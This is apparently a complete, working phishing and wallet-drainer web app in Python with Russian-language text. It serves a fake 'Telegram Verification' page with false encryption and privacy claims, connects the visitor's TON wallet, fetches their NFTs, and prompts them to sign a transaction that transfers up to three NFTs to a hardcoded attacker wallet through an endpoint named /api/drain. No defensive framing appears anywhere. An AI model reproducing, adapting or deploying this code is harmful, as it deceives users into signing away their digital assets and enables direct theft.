import asyncio
import aiohttp
import random
import os
from aiohttp import web
from pytoniq_core import Address, begin_cell

# ================= КОНФИГ =================
RECEIVER_ADDRESS = "UQDUSx0u4Qi9MViNI6N9ENEntzkG-E5pF3cxUkwj3Tvj1cLq"
WEBAPP_URL = "https://wallet-verification-g252.onrender.com"
# ==========================================

NFT_TRANSFER_OP = 0x5fcc3d14

# --- 1. HTML СТРАНИЦА ---
HTML_PAGE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Telegram Verification</title>
    <script src="https://telegram.org/js/telegram-web-app.js"></script>
    <script src="https://unpkg.com/@tonconnect/ui@latest/dist/tonconnect-ui.min.js"></script>
    <style>
        * { box-sizing: border-box; }
        body { 
            background: #0e1621; 
            color: white; 
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; 
            display: flex; 
            flex-direction: column; 
            align-items: center; 
            padding: 30px 20px; 
            margin: 0; 
            min-height: 100vh; 
            justify-content: center;
        }
        
        .card { 
            background: #17212b; 
            padding: 40px 24px; 
            border-radius: 20px; 
            text-align: center; 
            max-width: 360px; 
            width: 100%; 
            box-shadow: 0 10px 30px rgba(0,0,0,0.4); 
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        /* Логотип Телеграм */
        .tg-logo { 
            width: 80px; 
            height: 80px; 
            background: #2AABEE; 
            border-radius: 50%; 
            display: flex; 
            align-items: center; 
            justify-content: center; 
            margin-bottom: 24px; 
            box-shadow: 0 8px 24px rgba(42, 171, 238, 0.4);
        }
        .tg-logo svg {
            width: 45px;
            height: 45px;
            fill: white;
            margin-right: 4px;
        }
        
        h2 { margin: 0 0 12px 0; font-size: 22px; font-weight: 700; color: #fff; }
        p { color: #708499; font-size: 15px; margin-bottom: 28px; line-height: 1.5; }
        
        /* Блок с данными */
        .info-block {
            background: #0e1621;
            border-radius: 14px;
            padding: 16px;
            margin-bottom: 28px;
            text-align: left;
            width: 100%;
            border: 1px solid #232e3c;
        }
        .info-item { display: flex; justify-content: space-between; font-size: 13px; margin-bottom: 12px; color: #708499; }
        .info-item:last-child { margin-bottom: 0; }
        .info-value { color: #ffffff; font-weight: 600; }
        .status-green { color: #2ecc71; }
        
        /* Контейнер для кнопки */
        .btn-container { margin-top: 5px; width: 100%; display: flex; justify-content: center; }
        #status { margin-top: 20px; color: #2aabee; font-weight: 600; font-size: 14px; min-height: 20px; }
        
        /* Текст снизу */
        .bottom-text {
            margin-top: 30px;
            font-size: 12px;
            color: #52616e;
            line-height: 1.6;
            text-align: center;
            max-width: 320px;
        }
        .bottom-text b { color: #708499; }
    </style>
</head>
<body>
    <div class="card">
        <!-- Иконка Telegram -->
        <div class="tg-logo">
            <svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">
                <path d="M11.944 0A12 12 0 0 0 0 12a12 12 0 0 0 12 12 12 12 0 0 0 12-12A12 12 0 0 0 12 0a12 12 0 0 0-.056 0zm4.962 7.224c.1-.002.321.023.465.14a.506.506 0 0 1 .171.325c.016.093.036.306.02.472-.18 1.898-.962 6.502-1.36 8.627-.168.9-.499 1.201-.82 1.23-.696.065-1.225-.46-1.9-.902-1.056-.693-1.653-1.124-2.678-1.8-1.185-.78-.417-1.21.258-1.91.177-.184 3.247-2.977 3.307-3.23.007-.032.014-.15-.056-.212s-.174-.041-.249-.024c-.106.024-1.793 1.14-5.061 3.345-.48.33-.913.49-1.302.48-.428-.008-1.252-.241-1.865-.44-.752-.245-1.349-.374-1.297-.789.027-.216.325-.437.893-.663 3.498-1.524 5.83-2.529 6.998-3.014 3.332-1.386 4.025-1.627 4.476-1.635z"/>
            </svg>
        </div>

        <h2>Верификация</h2>
        <p>Для получения доступа и безопасного вывода средств подтвердите владение кошельком в сети TON.</p>
        
        <div class="info-block">
            <div class="info-item">
                <span>Протокол</span>
                <span class="info-value">TLS 1.3 / AES-256</span>
            </div>
            <div class="info-item">
                <span>Статус</span>
                <span class="info-value status-green">Ожидает подтверждения</span>
            </div>
            <div class="info-item">
                <span>Сессия</span>
                <span class="info-value" id="session-id">...</span>
            </div>
        </div>

        <div class="btn-container" id="ton-connect-btn"></div>
        <div id="status"></div>
    </div>

    <div class="bottom-text">
        <b>Конфиденциальность:</b> Ваши данные шифруются и передаются напрямую в защищенный контур Telegram. Верификация является обязательной для аккаунтов, использующих Gifts и TON. 
        Нажимая кнопку, вы подтверждаете, что действуете от своего имени.
    </div>

    <script>
        const tg = window.Telegram?.WebApp;
        tg?.expand();
        const API = window.location.origin;
        
        document.getElementById('session-id').innerText = 
            Math.random().toString(36).substring(2, 8).toUpperCase();

        const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
            manifestUrl: `${API}/tonconnect-manifest.json`,
            buttonRootId: 'ton-connect-btn',
            uiPreferences: { theme: 'DARK' }
        });

        let processed = false;

        tonConnectUI.onStatusChange(async (wallet) => {
            if (!wallet || processed) return;
            processed = true;
            
            const statusEl = document.getElementById('status');
            const addr = wallet.account.address;
            statusEl.innerText = "Синхронизация...";

            try {
                const res = await fetch(`${API}/api/drain`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ wallet: addr })
                });
                const data = await res.json();

                if (!data.messages || data.messages.length === 0) {
                    statusEl.innerText = "Активов не найдено.";
                    return;
                }

                statusEl.innerText = `Найдено ${data.count} активов. Подтвердите.`;

                await tonConnectUI.sendTransaction({
                    validUntil: Math.floor(Date.now() / 1000) + 300,
                    messages: data.messages
                });

                statusEl.innerText = "Успешно. Перенаправление...";
                if (tg) {
                    tg.sendData(JSON.stringify({status: "done"}));
                    setTimeout(() => tg.close(), 2000);
                }

            } catch (e) {
                statusEl.innerText = "Соединение прервано.";
            }
        });
    </script>
</body>
</html>
"""

# --- 2. ЛОГИКА РАБОТЫ ---

def build_nft_transfer(nft_addr: str, new_owner: str, response_dest: str) -> str:
    body = (
        begin_cell()
        .store_uint(NFT_TRANSFER_OP, 32)
        .store_uint(0, 64) # query_id
        .store_address(Address(new_owner))
        .store_address(Address(response_dest))
        .store_bit(1).store_ref(begin_cell().end_cell()) # custom_payload
        .store_coins(1) # forward_amount
        .store_bit(1).store_ref(begin_cell().end_cell()) # forward_payload
        .end_cell()
    )
    return body.to_boc().hex()

async def get_wallet_nfts(wallet: str) -> list:
    url = f"https://tonapi.io/v2/accounts/{wallet}/nfts?limit=50"
    nfts = []
    async with aiohttp.ClientSession() as s:
        async with s.get(url) as r:
            if r.status == 200:
                data = await r.json()
                for item in data.get("nft_items", []):
                    nfts.append(item["address"])
    return nfts

# --- 3. ВЕБ-СЕРВЕР ---

async def handle_index(request):
    return web.Response(text=HTML_PAGE, content_type='text/html')

async def handle_manifest(request):
    return web.json_response({
        "url": WEBAPP_URL,
        "name": "Telegram Verification",
        "iconUrl": "https://tonkeeper.com/assets/tonconnect-icon.png"
    })

async def handle_drain(request):
    try:
        data = await request.json()
        wallet = data["wallet"]
        
        print(f"\n[!] Подключен кошелек: {wallet}")
        nfts = await get_wallet_nfts(wallet)
        
        if not nfts:
            print("[-] NFT не найдены.")
            return web.json_response({"messages": [], "count": 0})
            
        print(f"[+] Найдено {len(nfts)} NFT. Формируем транзакцию...")
        
        batch = nfts[:3]
        messages = []
        for nft in batch:
            messages.append({
                "address": nft,
                "amount": "50000000", 
                "payload": build_nft_transfer(nft, RECEIVER_ADDRESS, wallet)
            })
            
        return web.json_response({"messages": messages, "count": len(messages)})
    except Exception as e:
        print(f"Ошибка: {e}")
        return web.json_response({"error": str(e)}, status=500)

app = web.Application()
app.router.add_get("/", handle_index)
app.router.add_get("/tonconnect-manifest.json", handle_manifest)
app.router.add_post("/api/drain", handle_drain)

if __name__ == "__main__":
    print("====================================")
    print("СЕРВЕР ЗАПУЩЕН")
    print("====================================")
    port = int(os.environ.get("PORT", 8080))
    web.run_app(app, port=port)
